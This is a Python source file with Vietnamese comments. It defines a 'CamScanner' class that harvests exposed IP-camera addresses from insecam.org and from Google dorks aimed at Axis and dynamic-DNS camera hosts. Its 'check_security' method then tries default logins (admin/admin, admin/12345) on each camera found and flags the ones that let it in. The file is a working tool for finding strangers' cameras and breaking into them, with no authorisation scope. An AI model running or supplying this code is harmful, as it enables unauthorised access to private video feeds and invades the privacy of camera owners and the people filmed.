import requests
import re
import time
from rich.console import Console
from rich.progress import Progress
from googlesearch import search

console = Console()

class CamScanner:
    def __init__(self):
        self.base_url = "http://www.insecam.org/en"
        self.headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        }
        # Powerful Dorks
        self.dorks = [
            'inurl:/view.shtml intitle:webcam',
            'inurl:/view/index.shtml',
            'inurl:viewerframe?mode=motion',
            'inurl:axis-cgi/mjpg/video.cgi',
            'intitle:"Live View / - AXIS"',
            'inurl:8080/cgi-bin/faststream.jpg'
        ]
        # Map for Insecam (No colon, properly formatted)
        self.tz_map = {
            "asia/saigon": "+0700",
            "asia/ho_chi_minh": "+0700",
            "asia/bangkok": "+0700",
            "asia/hong_kong": "+0800",
            "asia/tokyo": "+0900",
            "europe/berlin": "+0100",
            "europe/london": "+0000",
            "america/new_york": "-0500",
            "america/los_angeles": "-0800"
        }

    def get_cam_links(self, url, page=1):
        """Fetches camera links/IPs from a given page."""
        try:
            full_url = f"{url.rstrip('/')}/"
            params = {"page": page} if page > 1 else {}
            response = requests.get(full_url, headers=self.headers, params=params, timeout=15)
            
            # GIẢI PHÁP MẠNH: Tìm mọi chuỗi có dạng http://...
            # Cho phép bắt cả các đường dẫn dài để xử lý sau
            found = re.findall(r'https?://[a-zA-Z0-9\.-]+(?::[0-9]+)?/[^"\'\s>]+', response.text)
            
            # Blacklist thu gọn: Chỉ chặn những gì chắc chắn là rác
            blacklist = [
                "google.", "apple.", "facebook.", "twitter.", "static.", "yandex.", "yadro.ru", 
                "liveinternet.ru", "pagead", "analytics", "maxcdn", "bootstrap", "cloudflare", 
                "jquery", "cdnjs", "amazon", "aws", "azure", "microsoft", "github", "render", 
                "netlify", "vercel", "fastly", "akamai"
            ]
            
            results = []
            for link in found:
                lower_link = link.lower()
                
                # Check rác
                if any(b in lower_link for b in blacklist):
                    # Nếu có dấu hiệu camera cực mạnh thì vẫn giữ
                    if not any(target in lower_link for target in ["faststream.jpg", "mjpg", "/view", "oneshot", "video.cgi"]):
                        continue
                
                # ƯU TIÊN: Bắt các IP thuần (4 nhóm số) hoặc Domain có port/cam pattern
                match = re.search(r'(https?://(?:[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}|[a-zA-Z0-9\.-]+\.(?:no-ip\.org|duckdns\.org|viewnetcam\.com|dyndns\.org|ddns\.net))(?::[0-9]+)?)', link)
                if not match:
                    # Nếu không khớp pattern camera đặc thù, thử lại với IP:Port chung nhưng lọc kỹ
                    match = re.search(r'(https?://[a-zA-Z0-9\.-]+(?::[0-9]{2,5}))', link)
                
                if match:
                    clean_url = match.group(1).rstrip('/')
                    # Tránh các file rác
                    if not any(clean_url.endswith(ext) for ext in ['.js', '.css', '.png', '.jpg', '.gif', '.ico']):
                        results.append(clean_url)
                    elif any(target in lower_link for target in ["faststream.jpg", "mjpg", "video.cgi"]):
                        results.append(clean_url)
                    
            return list(set(results))
        except:
            return []

    def scan_google(self, keyword, num_results=20, dork_type="all"):
        """Uses Google Dorks to find cameras or domains."""
        results = []
        # LÀM SẠCH KEYWORD TUYỆT ĐỐI: Bỏ phẩy, chấm, khoảng trắng thừa
        clean_keyword = re.sub(r'[^\w\s/]', '', keyword).strip()
        
        if dork_type == "domain":
            # Dork trực diện vào các tên miền camera
            query = f'"{clean_keyword}" site:no-ip.org OR site:duckdns.org OR site:viewnetcam.com'
        else:
            # Dork tổng hợp
            query = f'intitle:"Live View / - AXIS" {clean_keyword}'
        
        try:
            import googlesearch
            # Giảm thời gian chờ để quét nhanh hơn
            search_gen = googlesearch.search(query)
            counter = 0
            for url in search_gen:
                if counter >= num_results: break
                u = str(url)
                # Lấy phần host
                match = re.search(r'(https?://(?:[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}|[a-zA-Z0-9\.-]+\.[a-z]{2,})(?::[0-9]+)?)', u)
                if match:
                    results.append(match.group(1))
                counter += 1
                time.sleep(0.5)
        except:
            pass
        return list(set(results))

    def generic_scan(self, sub_path, identifier, max_pages=3, dork_keyword=None):
        # Làm sạch identifier đầu vào
        identifier = identifier.strip().rstrip(',').rstrip('.')
        url = f"{self.base_url}/{sub_path}/{identifier}/"
        all_links = []
        
        with Progress() as progress:
            task = progress.add_task(f"[cyan]Hunting {identifier}...", total=max_pages)
            for page in range(1, max_pages + 1):
                links = self.get_cam_links(url, page)
                if links:
                    all_links.extend(links)
                progress.update(task, advance=1)
                if not links: break
                time.sleep(0.5)
        
        # Nếu vẫn không có gì, cưỡng bức tìm bằng Google Power Scan
        if not all_links:
            search_term = dork_keyword if dork_keyword else identifier
            # Bỏ mọi dấu phẩy/chấm ở search_term
            search_term = search_term.strip().rstrip(',').rstrip('.')
            console.print(f"[dim yellow]Retrying with Deep Search for '{search_term}'...[/dim yellow]")
            all_links.extend(self.scan_google(search_term))
            
        return list(set(all_links))

    def scan_by_country(self, country_code, max_pages=3):
        return self.generic_scan("bycountry", country_code, max_pages)

    def scan_by_manufacturer(self, manufacturer, max_pages=3):
        return self.generic_scan("bytype", manufacturer, max_pages)

    def scan_by_timezone(self, timezone, max_pages=3):
        key = timezone.lower().strip()
        offset = self.tz_map.get(key, timezone) 
        # Cần dork_keyword là tên múi giờ để Google dễ tìm
        return self.generic_scan("bytimezone", offset, max_pages, dork_keyword=timezone)

    def scan_by_location(self, tag, max_pages=3):
        return self.generic_scan("bytag", tag, max_pages)
    
    def scan_domains(self, keyword, num_results=20):
        return self.scan_google(keyword, num_results, dork_type="domain")

    def check_security(self, url):
        """A simple check for default credentials with strict verification."""
        try:
            # Bỏ qua ngay các link rác nếu lọt lưới
            garbage = ["yandex", "yadro", "liveinternet", "google", "apple", "facebook", "twitter", "static", "js", "css", "adsbygoogle", "analytics", "favicon"]
            if any(g in url.lower() for g in garbage):
                return "Ignored (System/CDN)"

            payloads = [
                ("/axis-cgi/admin/param.cgi", ('admin', 'admin')),
                ("/", ('admin', 'admin')),
                ("/", ('admin', '12345'))
            ]
            
            for path, auth in payloads:
                test_url = url.rstrip('/') + path
                r = requests.get(test_url, auth=auth, timeout=5)
                
                if r.status_code == 200:
                    content = r.text.lower()
                    # Phải có dấu hiệu của camera thực sự
                    signs = ["camera", "axis", "sony", "mobotix", "live view", "video", "fps", "stream", "resolution"]
                    if any(s in content for s in signs):
                        return f"CRITICAL: {auth[0]}/{auth[1]} works!"
                
            return "Secured (Login Required)"
        except:
            return "Connection Failed"
